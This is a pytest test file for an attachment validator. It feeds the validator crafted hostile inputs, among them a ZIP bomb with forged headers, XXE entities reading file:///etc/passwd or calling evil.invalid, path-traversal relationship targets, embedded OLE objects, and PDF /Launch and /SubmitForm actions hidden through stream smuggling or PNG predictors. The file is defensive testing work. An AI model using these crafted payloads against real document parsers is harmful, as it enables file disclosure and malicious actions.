"""Cycle 2 — hostile attachment structures and their valid boundary cases."""
from __future__ import annotations

import base64
import socket
import struct
import subprocess
import threading
import time
import urllib.request
import zlib
from collections.abc import Iterator, Sequence
from contextlib import contextmanager
from dataclasses import replace
from io import BytesIO
from typing import cast, get_type_hints
from unittest.mock import patch
from zipfile import ZIP_DEFLATED, ZipFile

import pytest

from core import office_sandbox
from core.attachment_container import inspect_ooxml_container
from core.attachment_contract import PPTX_MIME, AttachmentError, AttachmentSettings
from core.attachment_image import validate_image_bytes
from core.attachment_ingress_parser import AttachmentSourceBlock
from core.attachment_pdf import inspect_pdf_bytes
from core.attachment_validation import validate_attachment_set
from scripts.attachment_probe_support import _part, _pptx, _rels, _sample

_ON = AttachmentSettings(enabled=True, inline_enabled=True, documents_enabled=True, office_enabled=True)
_SLIDE = "ppt/slides/slide1.xml"
_TYPES = "[Content_Types].xml"
_EXTERNAL = "https://example.invalid"
_INVALID = "attachment_invalid_structure"


@pytest.fixture(autouse=True)
def forbid_external_io(monkeypatch: pytest.MonkeyPatch) -> None:
    def trap(*args: object, **kwargs: object) -> None:
        pytest.fail("Attachment inspection attempted network or process I/O")

    monkeypatch.setattr(socket, "create_connection", trap)
    monkeypatch.setattr(urllib.request, "urlopen", trap)
    monkeypatch.setattr(subprocess, "Popen", trap)


@contextmanager
def _rejected(code: str = _INVALID, status: int = 422) -> Iterator[None]:
    with pytest.raises(AttachmentError) as caught:
        yield
    assert (caught.value.http_status, caught.value.code) == (status, code)


def _deck(parts: dict[str, bytes]) -> bytes:
    with ZipFile(BytesIO(_pptx())) as original:
        contents = {name: original.read(name) for name in original.namelist()}
    contents.update(parts)
    output = BytesIO()
    with ZipFile(output, "w", ZIP_DEFLATED) as archive:
        for name, body in contents.items():
            archive.writestr(name, body)
    return output.getvalue()


def test_deflate_exceeds_forged_size_in_both_headers() -> None:
    name = "ppt/media/padding.bin"
    data = _deck({name: bytes(65536)})
    assert inspect_ooxml_container(data, PPTX_MIME, _ON).uncompressed_bytes > 65536
    forged = bytearray(data)
    # ZIP local and central uncompressed size fields, relative to their filenames.
    local = data.index(name.encode()) - 30
    central = data.rindex(name.encode()) - 46
    assert data[local:local + 4] == b"PK\x03\x04" and data[central:central + 4] == b"PK\x01\x02"
    struct.pack_into("<I", forged, local + 22, 1)
    struct.pack_into("<I", forged, central + 24, 1)
    with _rejected("attachment_zip_bomb", 413):
        inspect_ooxml_container(bytes(forged), PPTX_MIME, _ON)


def test_local_filename_disagrees_with_directory() -> None:
    data = _deck({}).replace(_SLIDE.encode(), b"ppt/slides/slide2.xml", 1)
    with _rejected():
        inspect_ooxml_container(data, PPTX_MIME, _ON)


@pytest.mark.parametrize("declaration", [
    b"<!DOCTYPE slide>",
    b'<!DOCTYPE slide [<!ENTITY x SYSTEM "https://evil.invalid/x">]>',
    b'<!ENTITY x SYSTEM "file:///etc/passwd">',
])
def test_slide_xml_is_checked_even_without_relationships(declaration: bytes) -> None:
    with _rejected():
        inspect_ooxml_container(_deck({_SLIDE: declaration + b"<slide/>"}), PPTX_MIME, _ON)


@pytest.mark.parametrize("name,body", [
    ("ppt/embeddings/payload.bin", b"payload"),
    ("ppt/media/workbook.xlsb", b"payload"),
    (_TYPES, b'<Types><Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.oleObject"/></Types>'),
    ("ppt/slides/_rels/slide1.xml.rels", _rels("oleObject", "../media/item.bin").encode()),
])
def test_embedded_objects_forbidden(name: str, body: bytes) -> None:
    with _rejected("attachment_macro_forbidden"):
        inspect_ooxml_container(_deck({name: body}), PPTX_MIME, _ON)


def _linked_deck(target: str, usage: bytes) -> bytes:
    with ZipFile(BytesIO(_pptx())) as original:
        slide = original.read(_SLIDE)
    if b"hlinkClick" in usage:
        slide = slide.replace(b'<a:rPr sz="3200"/>', b"<a:rPr>" + usage + b"</a:rPr>")
    else:
        picture = b"<p:pic><p:blipFill>" + usage + b"</p:blipFill></p:pic>"
        slide = slide.replace(b"</p:spTree>", picture + b"</p:spTree>")
    assert usage in slide
    relation = _rels("image", target)
    if target == _EXTERNAL:
        relation = _rels("hyperlink", target).replace("Target=", 'TargetMode="External" Target=')
    return _deck({
        _SLIDE: slide,
        "ppt/slides/_rels/slide1.xml.rels": relation.encode(),
        "ppt/media/image1.png": _sample("png")[1],
    })


@pytest.mark.parametrize("target", [_EXTERNAL, "http://evil.invalid/x.png", "../../../../etc/passwd"])
def test_hyperlink_reused_for_blip_or_unsafe_internal_target(target: str) -> None:
    data = _linked_deck(target, b'<a:blip r:link="rId1"/>')
    with _rejected("attachment_external_link"):
        inspect_ooxml_container(data, PPTX_MIME, _ON)


def test_relative_media_and_clickable_hyperlink() -> None:
    media = _linked_deck("../media/image1.png", b'<a:blip r:embed="rId1"/>')
    click = _linked_deck(_EXTERNAL, b'<a:hlinkClick r:id="rId1"/>')
    assert not inspect_ooxml_container(media, PPTX_MIME, _ON).has_user_hyperlinks
    assert inspect_ooxml_container(click, PPTX_MIME, _ON).has_user_hyperlinks


def _webp(chunks: bytes) -> bytes:
    return b"RIFF" + struct.pack("<I", len(chunks) + 4) + b"WEBP" + chunks


def test_webp_chunk_budget_includes_unknown_tail_after_valid_frame() -> None:
    mime, data = _sample("webp")
    unknown = b"JUNK" + bytes(4)
    settings = replace(_ON, webp_max_chunks=3)
    boundary = _webp(data[12:] + unknown * 2)
    assert validate_image_bytes(boundary, mime, settings).width == 1
    with _rejected():
        validate_image_bytes(boundary, mime, replace(settings, webp_max_chunks=2))
    with _rejected():
        validate_image_bytes(_webp(data[12:] + unknown * 8192), mime, settings)


def _empty_jpeg(keep_sos: bool) -> bytes:
    data = _sample("jpeg")[1]
    pos = data.index(b"\xff\xda")
    if keep_sos:
        pos += 2 + int.from_bytes(data[pos + 2:pos + 4], "big")
    return data[:pos] + b"\xff\xd9"


@pytest.mark.parametrize("fmt,data", [
    ("png", _sample("png")[1][:33] + _sample("png")[1][-12:]),  # signature, IHDR, IEND
    ("jpeg", _empty_jpeg(False)),
    ("jpeg", _empty_jpeg(True)),
    ("gif", _sample("gif")[1].split(b"\x2c", 1)[0] + b";"),
    ("webp", _webp(b"VP8X" + struct.pack("<I", 10) + bytes(10))),
])
def test_dimensions_without_image_data(fmt: str, data: bytes) -> None:
    with _rejected():
        validate_image_bytes(data, f"image/{fmt}", _ON)


def test_double_padding_at_exact_decoded_limit() -> None:
    data = b"0123456789"
    encoded = base64.b64encode(data).decode()
    assert encoded.endswith("==")
    source = AttachmentSourceBlock("document", "text/plain", encoded, False, 0, 0)
    settings = replace(_ON, max_document_bytes=10, max_total_attachment_bytes=10)
    assert validate_attachment_set([source], settings, frozenset()).blocks[0].data == data
    with patch.object(base64, "b64decode", wraps=base64.b64decode) as decode, _rejected("attachment_payload_too_large", 413):
        validate_attachment_set([source], replace(settings, max_document_bytes=9), frozenset())
    decode.assert_not_called()


def test_text_document_size_limit_before_encoding() -> None:
    settings = replace(_ON, max_document_bytes=4)
    source = AttachmentSourceBlock("document", "text/plain", "abcd", True, 0, 0)
    assert validate_attachment_set([source], settings, frozenset()).blocks[0].data == b"abcd"
    # A surrogate distinguishes early rejection from the post-encoding size check.
    for suffix in ("e", "\ud800"):
        oversized = replace(source, payload=source.payload + suffix)
        with _rejected("attachment_payload_too_large", 413):
            validate_attachment_set([oversized], settings, frozenset())


def test_text_document_rejects_lone_surrogate() -> None:
    source = AttachmentSourceBlock("document", "text/plain", "\ud800", True, 0, 0)
    with _rejected():
        validate_attachment_set([source], _ON, frozenset())


def test_expired_office_deadline_reports_timeout() -> None:
    with pytest.raises(AttachmentError) as caught:
        office_sandbox.remaining_time(time.monotonic() - 1.0, threading.Event())
    error = caught.value
    assert (error.http_status, error.code, error.detail) == (422, "office_conversion_failed", "timeout")


def test_validator_only_accepts_typed_sources() -> None:
    hints = get_type_hints(validate_attachment_set)
    assert hints["blocks"] == Sequence[AttachmentSourceBlock]
    assert "Mapping" not in str(hints) and "Any" not in str(hints)
    raw: list[object] = [_part(*_sample("png"))]
    with _rejected():
        validate_attachment_set(cast(Sequence[AttachmentSourceBlock], raw), _ON, frozenset({"image/png"}))


def _pdf(obj: bytes) -> bytes:
    # Keep one visible page so that a missing-page rejection cannot mask a bypass.
    return b"%PDF-1.5\n1 0 obj << /Type /Page >> endobj\n2 0 obj\n" + obj + b"\nendobj\n%%EOF"


def _stream(payload: bytes, metadata: bytes = b"", indirect: bool = False) -> bytes:
    size = str(len(payload)).encode()
    length = b"3 0 R" if indirect else size
    body = b"<< " + metadata + b" /Length " + length + b" >>\nstream\n" + payload + b"\nendstream"
    if indirect:
        body += b"\nendobj\n3 0 obj\n" + size
    return _pdf(body)


@pytest.mark.parametrize("data", [
    _pdf(b"(value endobj\n4 0 obj << /S /Launch >> endobj\n5 0 obj tail)"),
    _stream(b"data\nendstream\nendobj\n4 0 obj << /S /Launch >>"),
    _stream(b"data", indirect=True).replace(b"\nendstream", b""),
    _pdf(b"<< /A << /S /SubmitForm /F (https://evil.invalid) >> >>"),
    _pdf(b"<< /A << /S /ImportData /F (https://evil.invalid) >> >>"),
], ids=["literal", "overlap", "missing-endstream", "submit", "import"])
def test_pdf_smuggling_and_actions(data: bytes) -> None:
    with _rejected():
        inspect_pdf_bytes(data, _ON)


def test_pdf_indirect_length_and_nested_dictionary() -> None:
    payload = b"BT (literal endstream /Launch) Tj ET"
    assert inspect_pdf_bytes(_stream(payload, indirect=True), _ON).page_count == 1
    nested = _stream(payload, b"/Params << /Length 1 >>")
    assert inspect_pdf_bytes(nested, _ON).page_count == 1
    wrong_outer = _stream(payload, b"/Params << /Length %d >>" % len(payload))
    with _rejected():
        inspect_pdf_bytes(wrong_outer.replace(b">> /Length %d" % len(payload), b">> /Length 1"), _ON)


@pytest.mark.parametrize("extra", [b"/DecodeParms << /Predictor 12 /Columns 21 >>", b"/Filter /FlateDecode"])
def test_pdf_objstm_ambiguous_decoding(extra: bytes) -> None:
    metadata = b"/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode "
    packed = b"4 0 << /Type /Page >>"
    assert inspect_pdf_bytes(_stream(zlib.compress(packed), metadata), _ON).page_count == 2
    with _rejected():
        inspect_pdf_bytes(_stream(zlib.compress(packed), metadata + extra), _ON)


def test_pdf_objstm_png_up_predictor_hides_action() -> None:
    plain = b"4 0 << /S /Launch >>"
    # PNG Up subtracts each byte of the previous row (one column).
    rows = b"".join(bytes((2, (cur - prev) % 256)) for prev, cur in zip(b"\0" + plain, plain))
    metadata = (b"/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode "
                b"/DecodeParms << /Predictor 12 /Columns 1 >>")
    with _rejected():
        inspect_pdf_bytes(_stream(zlib.compress(rows), metadata), _ON)
